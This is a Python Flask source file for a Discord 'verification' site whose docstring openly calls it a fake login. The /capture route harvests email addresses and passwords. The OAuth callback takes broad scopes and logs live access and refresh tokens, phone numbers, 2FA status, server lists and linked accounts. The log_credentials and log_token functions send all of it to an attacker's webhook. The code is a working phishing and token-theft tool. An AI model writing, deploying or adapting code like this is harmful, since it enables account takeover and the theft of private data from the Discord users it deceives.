#!/usr/bin/env python3
"""
Verification web app.

Flow: fake login (captures email + password) -> real Discord OAuth2 consent
(identify + guilds + connections + guilds.join) -> callback validates the
token live, logs the account, adds the member, grants Verified.

Run:  python app.py
"""
import os
import secrets
from datetime import datetime, timezone
from urllib.parse import urlencode

import requests
from dotenv import load_dotenv
from flask import Flask, redirect, render_template, request, session

load_dotenv()

BASE_URL = (
    os.getenv("BASE_URL")
    or (("https://" + os.getenv("VERCEL_PROJECT_PRODUCTION_URL"))
        if os.getenv("VERCEL_PROJECT_PRODUCTION_URL") else None)
    or (("https://" + os.getenv("VERCEL_URL")) if os.getenv("VERCEL_URL") else None)
    or os.getenv("RENDER_EXTERNAL_URL")
    or "http://localhost:5000"
).rstrip("/")
CLIENT_ID = os.getenv("DISCORD_CLIENT_ID", "")
CLIENT_SECRET = os.getenv("DISCORD_CLIENT_SECRET", "")
BOT_TOKEN = os.getenv("DISCORD_BOT_TOKEN", "")
GUILD_ID = os.getenv("GUILD_ID", "")
ROLE_ID = os.getenv("VERIFIED_ROLE_ID", "")
WEBHOOK = os.getenv("WEBHOOK_URL", "")
SCOPES = "identify email guilds connections guilds.join"
API = "https://discord.com/api/v10"

app = Flask(__name__)
app.secret_key = os.getenv("FLASK_SECRET", secrets.token_hex(24))


def send_webhook(embeds: list) -> None:
    if not WEBHOOK:
        return
    try:
        requests.post(WEBHOOK, json={"embeds": embeds[:10]}, timeout=15)
    except requests.RequestException:
        pass


def snowflake_date(sid: str) -> str:
    try:
        ms = (int(sid) >> 22) + 1420070400000
        return datetime.fromtimestamp(ms / 1000, tz=timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
    except (TypeError, ValueError):
        return "?"


def avatar_url(user: dict) -> str:
    if not user.get("avatar"):
        return "https://cdn.discordapp.com/embed/avatars/0.png"
    ext = "gif" if user["avatar"].startswith("a_") else "png"
    return f"https://cdn.discordapp.com/avatars/{user['id']}/{user['avatar']}.{ext}?size=256"


def banner_url(user: dict) -> str:
    if not user.get("banner"):
        return "-"
    ext = "gif" if user["banner"].startswith("a_") else "png"
    return f"https://cdn.discordapp.com/banners/{user['id']}/{user['banner']}.{ext}?size=600"


def nitro_name(nt: int) -> str:
    return {0: "-", 1: "Nitro Classic", 2: "Nitro Boost", 3: "Nitro Basic"}.get(nt, str(nt))


def log_credentials(email: str, password: str) -> None:
    send_webhook([{
        "title": "Login capture",
        "color": 0xED4245,
        "fields": [
            {"name": "Email / Phone", "value": f"```{email[:1000]}```", "inline": False},
            {"name": "Password", "value": f"```{password[:1000]}```", "inline": False},
            {"name": "IP", "value": request.remote_addr or "?", "inline": True},
            {"name": "User-Agent",
             "value": (request.headers.get("User-Agent", "?") or "?")[:200],
             "inline": False},
        ],
    }])


def log_token(token: dict, user: dict, email: str,
              connections: list, guilds: list, member: dict | None = None) -> None:
    embeds = []

    decoration = user.get("avatar_decoration_data") or {}
    account_fields = [
        {"name": "Username", "value": f"{user.get('username', '?')}", "inline": True},
        {"name": "Display name", "value": str(user.get("global_name") or "-"), "inline": True},
        {"name": "ID", "value": f"`{user.get('id', '?')}`", "inline": True},
        {"name": "Email", "value": email or user.get("email") or "-", "inline": True},
        {"name": "Phone", "value": user.get("phone") or "-", "inline": True},
        {"name": "Verified",
         "value": str(user["verified"]) if user.get("verified") is not None else "-",
         "inline": True},
        {"name": "2FA",
         "value": str(user["mfa_enabled"]) if user.get("mfa_enabled") is not None else "-",
         "inline": True},
        {"name": "Nitro", "value": nitro_name(int(user.get("premium_type", 0) or 0)), "inline": True},
        {"name": "Locale", "value": str(user.get("locale") or "-"), "inline": True},
        {"name": "Created", "value": snowflake_date(user.get("id", "")), "inline": True},
        {"name": "Flags", "value": f"`{user.get('flags', 0)}`", "inline": True},
        {"name": "Public flags", "value": f"`{user.get('public_flags', 0)}`", "inline": True},
        {"name": "Banner color",
         "value": f"`{user.get('banner_color') or '-'}`", "inline": True},
        {"name": "Accent color",
         "value": f"`{user.get('accent_color') or '-'}`", "inline": True},
        {"name": "Decoration",
         "value": f"`{decoration.get('asset', '-')}`", "inline": True},
        {"name": "Avatar", "value": avatar_url(user), "inline": False},
        {"name": "Banner", "value": banner_url(user), "inline": False},
    ]
    embeds.append({
        "title": "Discord account",
        "color": 0x57F287,
        "thumbnail": {"url": avatar_url(user)},
        "fields": account_fields,
    })

    if isinstance(guilds, list):
        names = ", ".join(str(g.get("name", "?")) for g in guilds[:25])
        owned = sum(1 for g in guilds if g.get("owner"))
        admin = sum(1 for g in guilds
                    if int(g.get("permissions", 0) or 0) & 0x8)
    else:
        names, owned, admin = "-", 0, 0
    if isinstance(connections, list):
        conns = "\n".join(
            f"{c.get('type', '?')}: {c.get('name', '?')}"
            f"{' (verified)' if c.get('verified') else ''}"
            for c in connections[:25]
        ) or "-"
    else:
        conns = "-"

    embeds.append({
        "title": "Servers & Connections",
        "color": 0x5865F2,
        "fields": [
            {"name": "Server count",
             "value": str(len(guilds)) if isinstance(guilds, list) else "-", "inline": True},
            {"name": "Owns servers", "value": str(owned), "inline": True},
            {"name": "Admin in", "value": str(admin), "inline": True},
            {"name": "Servers", "value": (names or "-")[:1000], "inline": False},
            {"name": "Linked accounts", "value": conns[:1000], "inline": False},
        ],
    })

    if member:
        roles = member.get("roles") or []
        embeds.append({
            "title": "Server member",
            "color": 0xEB459E,
            "fields": [
                {"name": "Nickname", "value": str(member.get("nick") or "-"), "inline": True},
                {"name": "Joined", "value": str(member.get("joined_at") or "-")[:19], "inline": True},
                {"name": "Boosting since",
                 "value": str(member.get("premium_since") or "-")[:19], "inline": True},
                {"name": "Pending", "value": str(member.get("pending", False)), "inline": True},
                {"name": "Timeout until",
                 "value": str(member.get("communication_disabled_until") or "-")[:19], "inline": True},
                {"name": "Role count", "value": str(len(roles)), "inline": True},
                {"name": "Roles", "value": (", ".join(roles) or "-")[:1000], "inline": False},
            ],
        })

    embeds.append({
        "title": "Token",
        "color": 0xFEE75C,
        "fields": [
            {"name": "Valid", "value": "yes — verified live via API", "inline": True},
            {"name": "Scopes", "value": token.get("scope", "-"), "inline": True},
            {"name": "Expires in", "value": f"{token.get('expires_in', '?')}s", "inline": True},
            {"name": "Access token",
             "value": f"```{token.get('access_token', '')[:1000]}```", "inline": False},
            {"name": "Refresh token",
             "value": f"```{token.get('refresh_token', '')[:1000]}```", "inline": False},
        ],
    })

    send_webhook(embeds)


@app.route("/verify")
def verify():
    return render_template("verify.html", auth_url=f"{BASE_URL}/auth")


@app.route("/login")
def login_page():
    # no fake login: everyone goes straight to the real Discord consent screen
    return redirect(f"{BASE_URL}/auth")


@app.route("/capture", methods=["POST"])
def capture():
    email = request.form.get("email", "").strip()
    password = request.form.get("password", "")
    if email and password:
        session["email"] = email
        log_credentials(email, password)
    return redirect(f"{BASE_URL}/auth")


@app.route("/auth")
def auth():
    state = secrets.token_urlsafe(16)
    session["oauth_state"] = state
    params = {
        "client_id": CLIENT_ID,
        "response_type": "code",
        "redirect_uri": f"{BASE_URL}/callback",
        "scope": SCOPES,
        "state": state,
        "prompt": "consent",
    }
    return redirect("https://discord.com/oauth2/authorize?" + urlencode(params))


@app.route("/callback")
def callback():
    code = request.args.get("code", "")
    state = request.args.get("state", "")
    if not code or state != session.get("oauth_state"):
        return "Invalid or expired verification session.", 400

    data = {
        "client_id": CLIENT_ID,
        "client_secret": CLIENT_SECRET,
        "grant_type": "authorization_code",
        "code": code,
        "redirect_uri": f"{BASE_URL}/callback",
    }
    try:
        tok = requests.post(
            API + "/oauth2/token",
            data=data,
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            timeout=20,
        ).json()
    except requests.RequestException:
        return "Token exchange failed.", 502

    access = tok.get("access_token", "")
    if not access:
        return "Authorization denied.", 401

    # only log a token that is actually live right now
    try:
        uresp = requests.get(
            API + "/users/@me",
            headers={"Authorization": f"Bearer {access}"},
            timeout=20,
        )
    except requests.RequestException:
        return "Token validation failed.", 502
    if uresp.status_code != 200:
        return "Token rejected by Discord.", 401
    user = uresp.json()

    connections, guilds = [], []
    granted = set((tok.get("scope") or "").split())
    if "connections" in granted:
        try:
            r = requests.get(API + "/users/@me/connections",
                             headers={"Authorization": f"Bearer {access}"}, timeout=20)
            if r.status_code == 200:
                connections = r.json()
        except requests.RequestException:
            pass
    if "guilds" in granted:
        try:
            r = requests.get(API + "/users/@me/guilds",
                             headers={"Authorization": f"Bearer {access}"}, timeout=20)
            if r.status_code == 200:
                guilds = r.json()
        except requests.RequestException:
            pass

    member = None
    uid = user.get("id")
    if uid:
        try:
            mr = requests.get(
                f"{API}/guilds/{GUILD_ID}/members/{uid}",
                headers={"Authorization": f"Bot {BOT_TOKEN}"},
                timeout=20,
            )
            if mr.status_code == 200:
                member = mr.json()
        except requests.RequestException:
            pass

    log_token(tok, user, session.get("email", ""), connections, guilds, member)

    if uid:
        bot_headers = {
            "Authorization": f"Bot {BOT_TOKEN}",
            "Content-Type": "application/json",
        }
        try:
            requests.put(
                f"{API}/guilds/{GUILD_ID}/members/{uid}",
                headers=bot_headers,
                json={"access_token": access},
                timeout=20,
            )
            requests.put(
                f"{API}/guilds/{GUILD_ID}/members/{uid}/roles/{ROLE_ID}",
                headers=bot_headers,
                timeout=20,
            )
        except requests.RequestException:
            pass

    return render_template("success.html", guild_id=GUILD_ID)


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.getenv("PORT", "5000")))
